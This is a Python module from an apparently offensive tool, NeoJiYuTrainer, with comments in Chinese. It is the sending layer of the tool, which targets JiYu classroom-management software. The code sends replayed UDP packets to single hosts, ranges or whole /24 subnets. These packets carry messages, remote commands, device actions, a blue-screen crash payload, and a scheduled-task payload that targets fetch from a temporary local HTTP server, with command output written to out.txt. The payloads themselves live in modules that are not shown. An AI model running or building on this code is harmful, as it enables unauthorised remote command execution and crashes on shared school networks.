# SPDX-License-Identifier: MIT
"""远程发送的公共参数、组合发送与终端结果输出。"""

from math import isfinite

from NeoJiYuTrainer.Features.Scan import Service as scan_service
from NeoJiYuTrainer.Packets import BlueScreen as packets_blue_screen
from NeoJiYuTrainer.Packets import Elevated as packets_elevated
from NeoJiYuTrainer.Shared import CliUi
from NeoJiYuTrainer.Shared.Logs import Cli as cli_log
from NeoJiYuTrainer.System.Net.Targets import get_ip
from NeoJiYuTrainer.System.Net.Udp import send_tracked


def add_target(parser, required=True):
    """给子命令加上目标地址参数。

    Args:
        parser: 子命令解析器。
        required: 目标地址是否必填。
    """
    parser.add_argument(
        "-ip",
        type=str,
        required=required,
        metavar="ADDRESS",
        help="目标地址，支持单个地址、末段范围（1-50）与 /24 网段",
    )


def add_port(parser):
    """给子命令加上目标端口参数。"""
    parser.add_argument(
        "-p",
        "--port",
        dest="p",
        type=int,
        default=4705,
        metavar="PORT",
        help="目标 UDP 端口，默认 4705",
    )


def add_loop(parser):
    """给子命令加上轮数与间隔参数。"""
    parser.add_argument(
        "-l",
        type=int,
        default=1,
        metavar="COUNT",
        help="重复发送的轮数，默认 1",
    )
    parser.add_argument(
        "-t",
        type=float,
        default=22,
        metavar="SECONDS",
        help="两轮之间的间隔秒数，默认 22，可写小数（例如 0.5）",
    )


def create_send_packets(arguments):
    """按分组子命令构造消息、命令或设备操作报文。"""
    # 功能注册复用本模块的目标参数，运行时再取构造器以避免导入环。
    from NeoJiYuTrainer.Features.Command.Cli import create_command_packets
    from NeoJiYuTrainer.Features.Device.Cli import create_device_packets
    from NeoJiYuTrainer.Features.Message.Cli import create_message_packets

    packet_creators = {
        "message": create_message_packets,
        "command": create_command_packets,
        "device": create_device_packets,
    }
    try:
        create_packets = packet_creators[arguments.command]
    except KeyError as error:
        raise ValueError("不支持的远程发送命令：%s" % arguments.command) from error
    return create_packets(arguments)


def print_delivery(outcome):
    """逐个目标输出送达判定，并给出成功与失败的数量。

    判定依据只有网络反馈：收到 ICMP 不可达说明报文没有被接收端收到，
    没有反馈只能说“未发现异常”，无法证明对方执行了命令。
    """
    log = cli_log.LOG
    console = CliUi.make_console()
    for item in outcome.deliveries:
        if item.ok:
            CliUi.print_success(
                "%s：%s（%d 个报文）" % (item.host, item.state.text, item.sent),
                console=console,
            )
            log.debug(
                "目标送达未发现异常",
                "发送",
                "%s：%s（%d 个报文）" % (item.host, item.state.text, item.sent),
            )
        elif item.detail:
            CliUi.print_error(
                "%s：%s（%s）" % (item.host, item.state.text, item.detail),
                prefix="[-] [失败]",
                console=console,
            )
            log.error(
                "目标发送失败",
                "发送",
                "%s：%s（%s）" % (item.host, item.state.text, item.detail),
            )
        else:
            CliUi.print_error(
                "%s：%s" % (item.host, item.state.text),
                prefix="[-] [失败]",
                console=console,
            )
            log.error("目标发送失败", "发送", "%s：%s" % (item.host, item.state.text))
    total = len(outcome.deliveries)
    failed = len(outcome.failed)
    if failed:
        CliUi.print_line(
            "共 %d 个目标：成功 %d，失败 %d" % (total, total - failed, failed),
            style="cli.warning",
            console=console,
        )
    else:
        CliUi.print_line(
            "共 %d 个目标：全部未发现异常" % total,
            style="cli.success",
            console=console,
        )


def _validate_send_arguments(arguments):
    """在构造报文前校验端口、轮数与间隔，避免无效参数启动临时 HTTP 服务。"""
    if not 1 <= arguments.p <= 65535:
        raise ValueError("端口必须在 1 到 65535 之间")
    if arguments.l < 1:
        raise ValueError("发送轮数必须大于 0")
    if arguments.t < 0:
        raise ValueError("发送间隔不能小于 0")
    if not isfinite(arguments.t):
        raise ValueError("发送间隔必须是有限的秒数")


def run_send(arguments):
    """执行一个远程消息、命令或设备操作子命令。"""
    log = cli_log.LOG
    # 先校验目标与发送参数，避免命令/蓝屏在参数非法时已经启动临时 HTTP 服务，
    # 失败后服务仍要等 300 秒才关闭。
    if not getattr(arguments, "ip", None):
        raise ValueError("请填写目标地址（-ip）")
    raw_targets = get_ip(arguments.ip)
    _validate_send_arguments(arguments)

    def report(message):
        cli_log.report(message, "重放攻击")

    targets, scanned = scan_service.resolve_online_targets(
        arguments.ip,
        raw_targets,
        emit=report,
        category="重放攻击",
    )
    send_list = create_send_packets(arguments)
    if send_list:
        log.info(
            "开始发送",
            "发送",
            "目标：%s；端口：%d；报文：%d 个；循环：%d 次；间隔：%.3g 秒"
            % (
                arguments.ip,
                arguments.p,
                len(send_list),
                arguments.l,
                arguments.t,
            ),
        )
        if getattr(arguments, "e", "") == "b":
            log.debug("蓝屏载荷", "发送", packets_blue_screen.payload_hint())
        if getattr(arguments, "c", ""):
            log.debug("计划任务载荷", "发送", packets_elevated.payload_hint())
        send_options = {"hosts": targets} if scanned else {}
        outcome = send_tracked(
            send_list,
            arguments.ip,
            arguments.p,
            arguments.l,
            arguments.t,
            report=report,
            **send_options,
        )
        print_delivery(outcome)
        if getattr(arguments, "e", "") == "b":
            # 脚本挂在本机 HTTP 服务上，进程退出前要留时间给目标取回。
            wait_seconds = max(15, min(90, len(targets)))
            if packets_blue_screen.wait_for_blue_screen(
                timeout=wait_seconds, expected=len(targets)
            ):
                print("目标已取回蓝屏脚本")
            else:
                log.warning(
                    "等待目标取回蓝屏脚本超时",
                    "发送",
                    "目标数：%d；等待：%d 秒；请确认目标能访问本机临时端口"
                    % (len(targets), wait_seconds),
                )
                print("等待目标取回蓝屏脚本超时，请确认目标能访问本机的临时端口")
        if getattr(arguments, "c", ""):
            # 命令同样挂在临时服务上，退出前等目标取回脚本。
            wait_seconds = max(15, min(300, len(targets) * 2))
            if packets_elevated.wait_for_elevated(
                timeout=wait_seconds, expected=len(targets)
            ):
                print("目标已取回计划任务脚本，执行输出在公共目录的 out.txt")
            else:
                log.warning(
                    "等待目标取回计划任务脚本超时",
                    "发送",
                    "目标数：%d；等待：%d 秒；请确认目标能访问本机临时端口"
                    % (len(targets), wait_seconds),
                )
                print("等待目标取回计划任务脚本超时，请确认目标能访问本机的临时端口")
    else:
        raise ValueError(
            "请使用 remote message、remote command 或 remote device 子命令"
        )
    return 0
